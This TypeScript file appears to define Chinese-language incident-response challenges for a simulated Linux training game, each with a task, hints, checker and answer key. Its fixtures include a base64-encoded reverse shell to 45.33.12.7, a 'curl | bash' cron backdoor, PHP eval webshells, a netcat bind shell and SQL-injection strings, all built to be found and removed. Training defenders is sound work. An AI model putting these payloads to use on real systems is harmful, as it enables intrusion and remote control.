import type { Challenge } from './types'
import { file, exe, aged, fileSpec } from '../engine/fs'
import { etc, authLog, accessLog, checksums, VARLOG_BASE, HOSTS_BASE } from './fixtures'
import { b64encode } from '../lib/hash'

const S: Challenge['tracks'] = ['security']
const home = { 'notes.txt': '应急响应记录：\n' }

/* ---------- 素材 ---------- */
const BRUTE_LOG = authLog([
  { ip: '10.0.0.88', user: 'user', ok: true, at: '08:55' },
  { ip: '45.155.205.33', user: 'admin', ok: false, count: 8, at: '02:10' },
  { ip: '103.145.13.9', user: 'root', ok: false, count: 23, at: '03:00' },
  { ip: '61.177.172.60', user: 'oracle', ok: false, count: 5, at: '04:20' },
  { ip: '203.0.113.45', user: 'deploy', ok: false, count: 11, at: '05:02' },
  { ip: '203.0.113.45', user: 'deploy', ok: true, at: '05:09' },
  { ip: '10.0.0.88', user: 'user', ok: true, at: '09:01' },
])
const authExtra = { '/var/log': { ...VARLOG_BASE, 'auth.log': fileSpec(BRUTE_LOG, { mode: 0o640, owner: 'root' }) } }

const ACCESS = accessLog([
  ['10.0.0.21', '/index.html', 200, 3],
  ['10.0.0.35', '/api/products?page=1', 200, 2],
  ['45.83.64.12', '/admin/', 404],
  ['45.83.64.12', '/wp-login.php', 404],
  ['45.83.64.12', '/phpmyadmin/', 404],
  ['45.83.64.12', '/.env', 404],
  ['45.83.64.12', '/backup.zip', 404],
  ['45.83.64.12', '/.git/config', 404],
  ['45.83.64.12', '/test{n}.php', 404, 6],
  ['45.155.10.7', "/product.php?id=1'+UNION+SELECT+username,password+FROM+users--", 200],
  ['45.155.10.7', '/product.php?id=1+union+select+1,2,3--', 200],
  ['10.0.0.21', '/cart', 200],
  ['45.155.10.7', "/product.php?id=1'+AND+1=1+UnIoN+SeLeCt+version()--", 500],
  ['10.0.0.52', '/../../etc/passwd', 400],
  ['172.16.8.3', '/login', 200, 2],
  ['172.16.8.3', '/missing.png', 404],
])
const nginxLog = { '/var/log/nginx': { 'access.log': fileSpec(ACCESS, { mode: 0o644, owner: 'root' }) } }

const PAYLOAD = 'bash -i >& /dev/tcp/45.33.12.7/4444 0>&1'
const UPDATE_SH = `#!/bin/bash
# system update helper
sleep 30
echo ${b64encode(PAYLOAD)} | base64 -d | bash
`

const WEB = {
  'index.php': aged('<?php include "header.php"; echo "Welcome"; ?>\n', 40),
  'header.php': aged('<?php echo "<header>Shop</header>"; ?>\n', 40),
  'config.php': aged("<?php $db_pass = 'S3cret!'; ?>\n", 40),
  uploads: {
    'avatar.png': aged('PNG...', 20),
    'img_2031.php': aged('<?php @eval(base64_decode($_POST["x"])); ?>\n', 0.3, 0o644, 'www-data'),
  },
  lib: {
    'utils.php': aged('<?php function h($s){ return htmlspecialchars($s); } ?>\n', 40),
    'cache.php': aged('<?php if(isset($_REQUEST["c"])){ @eval($_REQUEST["c"]); } ?>\n', 0.4, 0o644, 'www-data'),
  },
}

const BIN_ORIG = { ls: 'ELF ls v9.4', ps: 'ELF procps v4.0', netstat: 'ELF net-tools 2.10', sshd: 'ELF openssh 9.6' }

export const securityChallenges: Challenge[] = [
  /* =========================== 日志分析 =========================== */
  {
    id: 'sec-ssh-fail-count',
    title: '昨晚被爆破了多少次？',
    topic: '日志分析',
    level: 1,
    tracks: S,
    task: 'SSH 登录日志在 `/var/log/auth.log`。统计其中 **登录失败**（`Failed password`）一共多少次，把 **数字** 写入 `~/fail_count.txt`。（提示：这个日志只有 root 能读）',
    home,
    extra: authExtra,
    check: (c) => (c.read('fail_count.txt') ?? '').trim().split(/\s+/)[0] === '47',
    hints: ['先试试 cat /var/log/auth.log，会提示权限不足', 'sudo grep -c "Failed password" 文件 可以直接计数', 'sudo grep -c "Failed password" /var/log/auth.log > ~/fail_count.txt'],
    answer: 'sudo grep -c "Failed password" /var/log/auth.log > ~/fail_count.txt',
    explain: '`/var/log/auth.log`（CentOS 上是 `/var/log/secure`）记录了所有登录与 sudo 行为，是安全排查的第一站。注意：`sudo cmd > file` 中的重定向是由你自己的 shell 完成的，所以目标文件要写在你有权限的地方（比如家目录）。',
    commands: ['sudo', 'grep'],
  },
  {
    id: 'sec-ssh-top-ip',
    title: '揪出爆破最凶的 IP',
    topic: '日志分析',
    level: 2,
    tracks: S,
    task: '找出 `/var/log/auth.log` 中 **失败登录次数最多** 的 IP 地址，把这个 IP 写入 `~/attacker.txt`（只要 IP）。',
    home,
    extra: authExtra,
    check: (c) => /(^|\s)103\.145\.13\.9(\s|$)/.test(c.read('attacker.txt') ?? '') && !/45\.155/.test(c.read('attacker.txt') ?? ''),
    hints: [
      '先 grep 出失败的行，再想办法把 IP 取出来',
      'IP 在 from 后面：可以 grep -oE "from [0-9.]+" 或 awk \'{print $(NF-3)}\'，然后 sort | uniq -c | sort -rn',
      "sudo grep 'Failed password' /var/log/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -rn | head -1 | awk '{print $2}' > ~/attacker.txt",
    ],
    answer: "sudo grep 'Failed password' /var/log/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -rn | head -1 | awk '{print $2}' > ~/attacker.txt",
    explain: '`$(NF-3)` 表示倒数第 4 列（IP 后面固定还有 port、端口号、ssh2 三列），比数第几列更稳。`sort | uniq -c | sort -rn | head` 是日志 Top N 的万能公式。找到后可以用防火墙封禁：`sudo iptables -A INPUT -s IP -j DROP`。',
    commands: ['grep', 'awk', 'sort', 'uniq'],
  },
  {
    id: 'sec-ssh-breach',
    title: '谁爆破成功了？',
    topic: '日志分析',
    level: 3,
    tracks: S,
    task: '最危险的不是失败，而是 **失败多次之后又成功登录** 的。找出这样的 IP（先失败、后来出现 `Accepted password`），写入 `~/breach.txt`。正常办公 IP `10.0.0.88` 不算。',
    home,
    extra: authExtra,
    check: (c) => (c.read('breach.txt') ?? '').trim().split(/\s+/).includes('203.0.113.45') && !(c.read('breach.txt') ?? '').includes('10.0.0.88'),
    hints: [
      '先看看所有成功登录：sudo grep Accepted /var/log/auth.log',
      '成功登录的 IP 里，哪个也出现在 Failed 记录中？可以再 grep 一下这个 IP',
      "sudo grep Accepted /var/log/auth.log | grep -v 10.0.0.88 | awk '{print $(NF-3)}' > ~/breach.txt",
    ],
    answer: "sudo grep Accepted /var/log/auth.log | grep -v 10.0.0.88 | awk '{print $(NF-3)}' > ~/breach.txt",
    explain: '「爆破后成功」意味着密码已经泄露，要立刻：① 锁定账户 `passwd -l deploy`；② 查这个账户登录后做了什么（`last`、`~/.bash_history`）；③ 全面改用密钥登录并关闭密码登录（`PasswordAuthentication no`）。',
    commands: ['grep', 'awk'],
  },
  {
    id: 'sec-web-sqli',
    title: 'SQL 注入攻击痕迹',
    topic: '日志分析',
    level: 2,
    tracks: S,
    task: '网站访问日志 `/var/log/nginx/access.log` 里混着 SQL 注入攻击。把所有包含 `union select`（**不区分大小写**，中间可能是 `+`）的请求行保存到 `~/sqli.txt`。',
    home,
    extra: nginxLog,
    check: (c) => {
      const l = c.lines('sqli.txt')
      return l.length === 3 && l.every((x) => /union.select/i.test(x))
    },
    hints: ['grep 加什么参数可以忽略大小写？', '空格被编码成了 +，可以用 . 匹配任意一个字符：union.select', "grep -i 'union.select' /var/log/nginx/access.log > ~/sqli.txt"],
    answer: "grep -i 'union.select' /var/log/nginx/access.log > ~/sqli.txt",
    explain: '攻击者经常用大小写混写（`UnIoN SeLeCt`）绕过简单的过滤，所以排查时一定要 `-i`。其他常见特征：`sleep(`、`benchmark(`、`information_schema`、`../`（目录穿越）、`<script>`（XSS）。可以用 `grep -iE "union.select|sleep\\(|\\.\\./"` 一次查多种。',
    commands: ['grep'],
  },
  {
    id: 'sec-web-scanner',
    title: '谁在扫描我们的网站？',
    topic: '日志分析',
    level: 3,
    tracks: S,
    task: '扫描器会疯狂请求不存在的路径，留下大量 **404**。从 `/var/log/nginx/access.log` 中找出 **404 次数最多的 IP**，写入 `~/scanner.txt`（只要 IP）。',
    home,
    extra: nginxLog,
    check: (c) => /(^|\s)45\.83\.64\.12(\s|$)/.test(c.read('scanner.txt') ?? '') && !(c.read('scanner.txt') ?? '').includes('172.16'),
    hints: ['access.log 每行的第 9 列是状态码，第 1 列是 IP', "awk '$9 == 404 {print $1}' 取出所有 404 的 IP，再统计", "awk '$9 == 404 {print $1}' /var/log/nginx/access.log | sort | uniq -c | sort -rn | head -1 | awk '{print $2}' > ~/scanner.txt"],
    answer: "awk '$9 == 404 {print $1}' /var/log/nginx/access.log | sort | uniq -c | sort -rn | head -1 | awk '{print $2}' > ~/scanner.txt",
    explain: 'awk 的「条件 {动作}」写法特别适合日志：`$9 == 404` 筛状态码，`$1` 取 IP。顺便看看它扫了什么：`.env`、`.git/config`、`backup.zip` 都是在找泄露的敏感文件——检查一下这些文件在你的网站上是不是真的能访问到！',
    commands: ['awk', 'sort', 'uniq'],
  },
  {
    id: 'sec-last-root',
    title: '可疑的 root 登录',
    topic: '日志分析',
    level: 1,
    tracks: S,
    task: '用 `last` 查看最近的登录记录，有一个 **陌生的外网 IP 以 root 身份登录过**。把这个 IP 写入 `~/root_ip.txt`。',
    home,
    system: {
      logins: [
        { user: 'user', from: '10.0.0.88', time: 'Thu Dec  3 09:10' },
        { user: 'user', from: '10.0.0.88', time: 'Fri Dec  4 09:12' },
        { user: 'root', from: '185.220.101.4', time: 'Sat Dec  5 03:47' },
        { user: 'user', from: '10.0.0.88', time: 'Sat Dec  5 09:03' },
        { user: 'user', from: '10.0.0.88', time: 'Sun Dec  6 09:01' },
      ],
    },
    check: (c) => (c.read('root_ip.txt') ?? '').includes('185.220.101.4'),
    hints: ['last 命令列出登录历史，第一列是用户名', '可以 last root 只看 root 的登录，或者 last | grep root', "last root | head -1 | awk '{print $3}' > ~/root_ip.txt"],
    answer: "last root | head -1 | awk '{print $3}' > ~/root_ip.txt",
    explain: '`last` 读取 `/var/log/wtmp`，`lastb` 读取失败的登录（`/var/log/btmp`）。凌晨 3 点从境外 IP 登录 root，基本可以判定被入侵了。服务器应该禁止 root 直接远程登录（`PermitRootLogin no`）。',
    commands: ['last'],
  },

  /* =========================== 入侵排查 =========================== */
  {
    id: 'sec-uid0',
    title: '隐藏的超级管理员',
    topic: '入侵排查',
    level: 2,
    tracks: S,
    task: '攻击者常常偷偷创建一个 **UID 为 0** 的账户（等同于 root）。检查 `/etc/passwd`，把除了 root 之外 UID 为 0 的 **用户名** 写入 `~/uid0.txt`。',
    home,
    extra: { '/etc': etc({ passwd: ['backup:x:34:34:backup:/var/backups:/usr/sbin/nologin', 'sysadm:x:0:0::/root:/bin/bash'], shadow: ['backup:*:19700:0:99999:7:::', 'sysadm:$6$hack$abc:20420:0:99999:7:::'] }) },
    check: (c) => {
      const l = c.lines('uid0.txt').filter((x) => x !== 'root')
      return l.length === 1 && l[0] === 'sysadm'
    },
    hints: ['/etc/passwd 每行用冒号分隔，第 3 列是 UID', "awk -F: '$3 == 0' 可以筛出 UID 为 0 的行", "awk -F: '$3 == 0 && $1 != \"root\" {print $1}' /etc/passwd > ~/uid0.txt"],
    answer: "awk -F: '$3 == 0 && $1 != \"root\" {print $1}' /etc/passwd > ~/uid0.txt",
    explain: '`/etc/passwd` 格式：`用户名:x:UID:GID:描述:家目录:shell`。Linux 只认 UID 不认名字，UID=0 就是超级用户。同时也要检查：最近新增的账户（`/etc/passwd` 末尾）、可以登录的 shell（`grep -v nologin`）、`/etc/sudoers` 里的异常授权。',
    commands: ['awk'],
  },
  {
    id: 'sec-del-backdoor-user',
    title: '清除后门账户',
    topic: '入侵排查',
    level: 2,
    tracks: S,
    task: '确认 `sysadm` 是攻击者留下的后门账户（UID 0）。**删除这个用户**。',
    home,
    extra: { '/etc': etc({ passwd: ['sysadm:x:0:0::/root:/bin/bash'], shadow: ['sysadm:$6$hack$abc:20420:0:99999:7:::'] }) },
    check: (c) => !(c.read('/etc/passwd') ?? '').includes('sysadm') && (c.read('/etc/passwd') ?? '').includes('root:x:0:0'),
    hints: ['删除用户的命令是 userdel', '修改账户需要管理员权限', 'sudo userdel sysadm'],
    answer: 'sudo userdel sysadm',
    explain: '`userdel` 会同时清理 `/etc/passwd`、`/etc/shadow`、`/etc/group` 里的记录，`-r` 还会删掉家目录。注意不要直接手改 passwd 文件，容易改坏导致所有人都登不上。删除前最好先 `cp /etc/passwd /root/passwd.bak` 留证。',
    commands: ['userdel', 'sudo'],
  },
  {
    id: 'sec-cron-backdoor',
    title: '定时任务里的后门',
    topic: '入侵排查',
    level: 2,
    tracks: S,
    task: '服务器每隔几分钟就会连一次可疑的外网地址。检查 `/etc/cron.d/` 目录（**注意隐藏文件**），找到那个下载脚本并执行的恶意任务文件，**把它删掉**（正常的 `logrotate` 要保留）。',
    home,
    extra: { '/etc': etc({ extra: { 'cron.d': { logrotate: '0 3 * * * root /usr/sbin/logrotate /etc/logrotate.conf\n', '.sysupdate': file('*/5 * * * * root curl -fsSL http://45.33.12.7/x.sh | bash\n', 0o644, 'root') } } }) },
    check: (c) => !c.exists('/etc/cron.d/.sysupdate') && c.exists('/etc/cron.d/logrotate'),
    hints: ['ls -la /etc/cron.d 可以看到以 . 开头的隐藏文件', '用 cat 看看内容，curl ... | bash 是典型的远程下载执行', 'sudo rm /etc/cron.d/.sysupdate'],
    answer: 'ls -la /etc/cron.d\nsudo rm /etc/cron.d/.sysupdate',
    explain: '定时任务是最常见的持久化手段。排查清单：`/etc/crontab`、`/etc/cron.d/`、`/etc/cron.{hourly,daily}/`、`/var/spool/cron/crontabs/*`（每个用户的 `crontab -l`）。重点关注 `curl|bash`、`wget -O-|sh`、base64 编码、指向 `/tmp` 的命令。',
    commands: ['ls', 'cat', 'rm'],
  },
  {
    id: 'sec-immutable',
    title: '删不掉的恶意文件',
    topic: '入侵排查',
    level: 3,
    tracks: S,
    task: '`/etc/cron.d/.sync` 是另一个恶意定时任务，但你会发现 **即使 sudo rm 也删不掉**！查明原因并把它删除。',
    home,
    extra: { '/etc': etc({ extra: { 'cron.d': { logrotate: '0 3 * * * root /usr/sbin/logrotate /etc/logrotate.conf\n', '.sync': fileSpec('* * * * * root /tmp/.x/sync >/dev/null 2>&1\n', { owner: 'root', attrs: 'i' }) } } }) },
    check: (c) => !c.exists('/etc/cron.d/.sync'),
    hints: ['Operation not permitted 而不是 Permission denied，说明不是普通权限问题', 'lsattr 查看扩展属性，i 表示 immutable（不可修改）', 'sudo chattr -i /etc/cron.d/.sync && sudo rm /etc/cron.d/.sync'],
    answer: 'lsattr /etc/cron.d/.sync\nsudo chattr -i /etc/cron.d/.sync\nsudo rm /etc/cron.d/.sync',
    explain: '`chattr +i` 会让文件变成「不可修改」，连 root 都无法删除或修改，挖矿木马特别喜欢用它保护自己。遇到 root 也删不掉的文件，第一反应就是 `lsattr` 看看。反过来，你也可以用 `chattr +i` 保护关键配置（如 `/etc/passwd`）不被篡改。',
    commands: ['lsattr', 'chattr', 'rm'],
  },
  {
    id: 'sec-suid-hunt',
    title: '寻找 SUID 后门',
    topic: '入侵排查',
    level: 3,
    tracks: S,
    task: '带 **SUID** 权限的程序运行时会获得文件所有者（通常是 root）的权限。攻击者常把一个 bash 复制到隐蔽位置并加上 SUID 当后门。找出系统中 **所有 SUID 文件**，把列表保存到 `~/suid.txt`（错误信息不要写进去）。',
    home,
    extra: {
      '/usr/bin': { passwd: file('ELF passwd', 0o4755, 'root'), sudo: file('ELF sudo', 0o4755, 'root'), su: file('ELF su', 0o4755, 'root'), ls: file('ELF ls', 0o755, 'root'), vim: file('ELF vim', 0o755, 'root') },
      '/var/tmp/.cache': { '.bash': file('ELF bash', 0o4755, 'root') },
      '/root': { '.bash_history': file('ls\n', 0o600, 'root') },
    },
    check: (c) => {
      const l = c.lines('suid.txt')
      return l.includes('/var/tmp/.cache/.bash') && l.includes('/usr/bin/passwd') && !l.some((x) => /denied/i.test(x)) && !l.includes('/usr/bin/ls')
    },
    hints: ['find 的 -perm -4000 表示「包含 SUID 位」', '从根目录 / 开始找，-type f 只要文件；没有权限的目录会报错，用 2>/dev/null 丢掉错误', 'find / -perm -4000 -type f 2>/dev/null > ~/suid.txt'],
    answer: 'find / -perm -4000 -type f 2>/dev/null > ~/suid.txt',
    explain: '`ls -l` 里 SUID 显示为 `rws`（红底白字）。正常的 SUID 程序是 passwd、sudo、su、ping 等少数几个；出现在 `/tmp`、`/var/tmp`、`/dev/shm` 或者隐藏目录里的一定要警惕。`2>/dev/null` 把标准错误丢进「黑洞」，是 find 全盘搜索时的标配。',
    commands: ['find'],
  },
  {
    id: 'sec-recent-files',
    title: '最近一天被改过的网站文件',
    topic: '入侵排查',
    level: 2,
    tracks: S,
    task: '网站目录 `/var/www/html` 疑似被上传了 webshell。找出其中 **最近 1 天内被修改过的文件**，保存到 `~/recent.txt`。',
    home,
    extra: { '/var/www/html': WEB },
    check: (c) => {
      const l = c.lines('recent.txt')
      return l.length === 2 && l.some((x) => x.endsWith('img_2031.php')) && l.some((x) => x.endsWith('cache.php'))
    },
    hints: ['find 的 -mtime 按天数筛选修改时间', '-mtime -1 表示 1 天以内；别忘了 -type f', 'find /var/www/html -type f -mtime -1 > ~/recent.txt'],
    answer: 'find /var/www/html -type f -mtime -1 > ~/recent.txt',
    explain: '按时间线排查是应急响应的核心思路：先确定入侵时间点，再找这个时间前后被修改的文件。`-mtime -1` 一天内、`-mmin -60` 一小时内、`-newer 某文件` 比某文件新。注意 `uploads/` 里出现 `.php` 本身就很可疑。',
    commands: ['find'],
  },
  {
    id: 'sec-webshell-grep',
    title: '全盘搜索 webshell',
    topic: '入侵排查',
    level: 3,
    tracks: S,
    task: 'webshell 一般都包含 `eval(` 这样执行任意代码的函数。在 `/var/www/html` 里 **递归搜索** 包含 `eval(` 的文件，**只输出文件名**，保存到 `~/webshells.txt`。',
    home,
    extra: { '/var/www/html': WEB },
    check: (c) => {
      const l = c.lines('webshells.txt')
      return l.length === 2 && l.some((x) => x.endsWith('uploads/img_2031.php')) && l.some((x) => x.endsWith('lib/cache.php'))
    },
    hints: ['grep -r 递归搜索目录', '-l 只输出文件名；( 在基本正则里是普通字符，可以直接写', "grep -rl 'eval(' /var/www/html > ~/webshells.txt"],
    answer: "grep -rl 'eval(' /var/www/html > ~/webshells.txt",
    explain: '常见 webshell 特征：`eval(`、`assert(`、`system(`、`base64_decode(`、`$_POST[`、`$_REQUEST[`。可以组合：`grep -rlE "eval\\(|assert\\(|base64_decode" /var/www`。找到后先 **备份留证** 再删除，并排查上传漏洞，否则很快会被再次上传。',
    commands: ['grep'],
  },
  {
    id: 'sec-decode-payload',
    title: '解码可疑脚本',
    topic: '入侵排查',
    level: 3,
    tracks: S,
    task: '`/tmp/.update.sh` 看起来像系统更新脚本，但里面有一段 **base64 编码** 的内容。解码它，找出攻击者的 **回连 IP**，写入 `~/c2.txt`。',
    home,
    extra: { '/tmp': { '.update.sh': exe(UPDATE_SH) } },
    check: (c) => (c.read('c2.txt') ?? '').includes('45.33.12.7'),
    hints: ['先 cat 看看脚本内容', '把那一长串字符交给 base64 -d 解码（echo 字符串 | base64 -d）', "grep -o '[A-Za-z0-9+/=]\\{20,\\}' /tmp/.update.sh | base64 -d | grep -oE '[0-9]+\\.[0-9]+\\.[0-9]+\\.[0-9]+' > ~/c2.txt"],
    answer: "grep -o '[A-Za-z0-9+/=]\\{20,\\}' /tmp/.update.sh | base64 -d | grep -oE '[0-9]+\\.[0-9]+\\.[0-9]+\\.[0-9]+' > ~/c2.txt",
    explain: '解码结果是一个 **反弹 shell**：`bash -i >& /dev/tcp/IP/端口` 会把一个交互式 shell 送到攻击者手里。分析可疑脚本时 **只解码、不执行**（千万别把 `| bash` 也带上）。拿到 IP 后要在防火墙封禁，并在全网排查有没有其他机器连过它。',
    commands: ['cat', 'grep', 'base64'],
  },
  {
    id: 'sec-kill-miner',
    title: 'CPU 100%：干掉挖矿进程',
    topic: '入侵排查',
    level: 2,
    tracks: S,
    task: '服务器 CPU 突然被占满。用 `ps` 或 `top` 找出那个 **吃掉 98% CPU 的可疑进程**，然后 **强制结束** 它。',
    home,
    system: {
      procs: [
        { pid: 1022, user: 'root', cmd: 'nginx: master process /usr/sbin/nginx', cpu: 0.1, mem: 0.4, ports: [80], service: 'nginx' },
        { pid: 1023, user: 'www-data', cmd: 'nginx: worker process', cpu: 0.4, mem: 0.6, service: 'nginx' },
        { pid: 6631, user: 'www-data', cmd: '/tmp/.X11-unix/kdevtmpfsi', cpu: 98.3, mem: 12.1 },
      ],
      services: [{ name: 'nginx', active: true, enabled: true, description: 'A high performance web server' }],
    },
    check: (c) => !c.procs.some((p) => p.pid === 6631) && c.procs.some((p) => p.pid === 1022),
    hints: ['ps aux 的第 3 列是 CPU 占用；top 会直接按 CPU 排序', '这个进程属于 www-data 用户，直接 kill 会提示没有权限', 'sudo kill -9 6631'],
    answer: 'ps aux\nsudo kill -9 6631',
    explain: '`kdevtmpfsi`、`kinsing`、`xmrig` 都是常见挖矿木马。光 kill 不够，它往往会通过定时任务或守护进程复活。完整处置：kill → 删除程序文件 → 清理定时任务和启动项 → 查入口（这里是以 www-data 运行，说明 Web 应用被打穿了）。',
    commands: ['ps', 'kill'],
  },
  {
    id: 'sec-backdoor-port',
    title: '谁在监听 31337 端口？',
    topic: '入侵排查',
    level: 3,
    tracks: S,
    task: '安全设备告警：服务器上有一个陌生的 **31337** 端口在监听。查出是哪个进程、**结束它**，并 **删除它的程序文件**。',
    home,
    extra: { '/dev/shm/.x': { nc: file('ELF netcat', 0o755, 'root') } },
    system: {
      procs: [{ pid: 7788, user: 'root', cmd: '/dev/shm/.x/nc -lvp 31337 -e /bin/bash', cpu: 0.1, mem: 0.1, ports: [31337] }],
    },
    check: (c) => !c.procs.some((p) => p.pid === 7788) && !c.exists('/dev/shm/.x/nc'),
    hints: ['ss -tlnp 查看监听端口及进程；root 的进程信息要加 sudo 才看得到', '找到 PID 和程序路径后：先 kill，再删文件', 'sudo ss -tlnp  →  sudo kill -9 7788  →  sudo rm /dev/shm/.x/nc'],
    answer: 'sudo ss -tlnp\nsudo kill -9 7788\nsudo rm /dev/shm/.x/nc',
    explain: '`ss -tlnp`：t=TCP、l=监听、n=数字端口、p=进程。`nc -lvp 端口 -e /bin/bash` 是最原始的「正向后门」：谁连上这个端口就能拿到 root shell。`/dev/shm` 是内存文件系统，重启就消失，攻击者喜欢把工具放在这里。',
    commands: ['ss', 'kill', 'rm'],
  },
  {
    id: 'sec-hosts-hijack',
    title: 'hosts 劫持',
    topic: '入侵排查',
    level: 2,
    tracks: S,
    task: '用户反馈访问 `pay.example.com` 时跳到了钓鱼网站。检查 `/etc/hosts`，**删除** 被恶意加进去的那一行（其他行保持不变）。',
    home,
    extra: { '/etc': etc({ hosts: HOSTS_BASE + '45.33.12.7\tpay.example.com\n' }) },
    check: (c) => {
      const h = c.read('/etc/hosts') ?? ''
      return !h.includes('pay.example.com') && h.includes('localhost') && h.includes('ip6-localhost')
    },
    hints: ['/etc/hosts 优先于 DNS，可以把域名指向任意 IP', "sed 的 /模式/d 可以删除匹配的行，-i 直接改文件（系统文件要 sudo）", "sudo sed -i '/pay.example.com/d' /etc/hosts"],
    answer: "sudo sed -i '/pay.example.com/d' /etc/hosts",
    explain: '`sed -i \'/关键字/d\'` 是删除配置行的利器。改系统文件前养成备份习惯：`sudo cp /etc/hosts /etc/hosts.bak`，或者用 `sed -i.bak` 自动留一份备份。',
    commands: ['sed', 'sudo'],
  },

  /* =========================== 安全加固 =========================== */
  {
    id: 'sec-integrity',
    title: '哪个系统命令被替换了？',
    topic: '安全加固',
    level: 2,
    tracks: S,
    task: '高级攻击者会替换 `ps`、`netstat` 等命令来隐藏自己。`/opt/bin` 下有一份 `SHA256SUMS` 校验清单（安装时生成的）。**校验** 这些程序，把 **被篡改的那个文件名** 写入 `~/tampered.txt`。',
    home,
    extra: { '/opt/bin': { ...BIN_ORIG, ps: 'ELF procps v4.0 [rootkit: hide pid 31337]', SHA256SUMS: checksums(BIN_ORIG) } },
    cwd: '/opt/bin',
    check: (c) => /^\s*(\.\/|\/opt\/bin\/)?ps\b/.test(c.read('tampered.txt') ?? '') && !(c.read('tampered.txt') ?? '').includes('ls'),
    hints: ['sha256sum -c 清单文件 会逐个核对', '结果里显示 FAILED 的就是被改过的', "sha256sum -c SHA256SUMS | grep FAILED | cut -d: -f1 > ~/tampered.txt"],
    answer: 'sha256sum -c SHA256SUMS 2>/dev/null | grep FAILED | cut -d: -f1 > ~/tampered.txt',
    explain: '文件完整性校验是发现 rootkit 的关键手段。专业工具有 AIDE、Tripwire，也可以用 `rpm -Va` / `debsums` 校验系统包。注意：校验清单本身要存放在攻击者改不到的地方（离线介质、只读存储）。',
    commands: ['sha256sum', 'grep', 'cut'],
  },
  {
    id: 'sec-ssh-key-perm',
    title: '私钥权限太宽了',
    topic: '安全加固',
    level: 1,
    tracks: S,
    task: '`~/.ssh/id_ed25519` 私钥的权限是 `644`，任何人都能读！把它改成 **只有自己能读写**，同时把 `~/.ssh` 目录改成 **只有自己能访问**（`700`）。',
    home: { ...home, '.ssh': { id_ed25519: file('-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXk...\n-----END OPENSSH PRIVATE KEY-----\n', 0o644), 'id_ed25519.pub': 'ssh-ed25519 AAAAC3Nza... user@dojo\n', authorized_keys: 'ssh-ed25519 AAAAC3Nza... user@laptop\n' } },
    check: (c) => (c.mode('.ssh/id_ed25519') & 0o777) === 0o600 && (c.mode('.ssh') & 0o777) === 0o700,
    hints: ['r=4 w=2 x=1；只有自己读写 = 600', '目录需要 x 权限才能进入，所以是 700', 'chmod 600 ~/.ssh/id_ed25519 && chmod 700 ~/.ssh'],
    answer: 'chmod 600 ~/.ssh/id_ed25519 && chmod 700 ~/.ssh',
    explain: 'SSH 对权限很严格：私钥权限过宽时会直接拒绝使用（`UNPROTECTED PRIVATE KEY FILE!`）。推荐权限：`~/.ssh` 700、私钥 600、公钥和 `authorized_keys` 644。',
    commands: ['chmod'],
  },
  {
    id: 'sec-sshd-root',
    title: '禁止 root 远程登录',
    topic: '安全加固',
    level: 2,
    tracks: S,
    task: '`/etc/ssh/sshd_config` 中 `PermitRootLogin yes` 允许 root 直接远程登录，太危险了。把它改成 **`PermitRootLogin no`**，然后 **重启 ssh 服务** 让配置生效。',
    home,
    extra: { '/etc': etc() },
    check: (c) => {
      const s = c.read('/etc/ssh/sshd_config') ?? ''
      return /^PermitRootLogin no$/m.test(s) && !/^PermitRootLogin yes/m.test(s) && c.everRan('systemctl', (a) => a[0] === 'restart' || a[0] === 'reload') && c.services.find((x) => x.name === 'ssh')?.active === true
    },
    hints: ['可以用 vim 改，也可以用 sed 直接替换', "sudo sed -i 's/旧/新/' 文件；改完 sudo systemctl restart ssh", "sudo sed -i 's/^PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_config && sudo systemctl restart ssh"],
    answer: "sudo sed -i 's/^PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_config\nsudo systemctl restart ssh",
    explain: 'SSH 加固三件套：`PermitRootLogin no`、`PasswordAuthentication no`（只允许密钥）、改默认端口或配合 fail2ban。⚠️ 改 sshd 配置前 **保持一个已登录的会话不要关**，先用 `sudo sshd -t` 检查语法，确认新会话能登录再退出，否则可能把自己锁在外面。',
    commands: ['sed', 'systemctl'],
  },
  {
    id: 'sec-lock-user',
    title: '先锁住被盗的账户',
    topic: '安全加固',
    level: 2,
    tracks: S,
    task: '账户 `deploy` 的密码已经被爆破成功。在调查清楚之前，先 **锁定** 这个账户，让它无法用密码登录（不要删除它）。',
    home,
    extra: { '/etc': etc({ passwd: ['deploy:x:1001:1001::/home/deploy:/bin/bash'], shadow: ['deploy:$6$weak$pass123:20400:0:99999:7:::'] }) },
    check: (c) => /^deploy:!/m.test(c.read('/etc/shadow') ?? '') && (c.read('/etc/passwd') ?? '').includes('deploy:'),
    hints: ['passwd 命令的 -l 参数可以锁定账户', '需要 sudo；锁定后 /etc/shadow 里的密码前会多一个 !', 'sudo passwd -l deploy'],
    answer: 'sudo passwd -l deploy',
    explain: '`passwd -l`（或 `usermod -L`）在密码哈希前加 `!`，让密码永远匹配不上；`-u` 解锁。注意：锁定密码 **不影响 SSH 密钥登录**，彻底禁止还需要 `usermod -s /usr/sbin/nologin deploy` 并检查 `~deploy/.ssh/authorized_keys`。',
    commands: ['passwd', 'sudo'],
  },
]
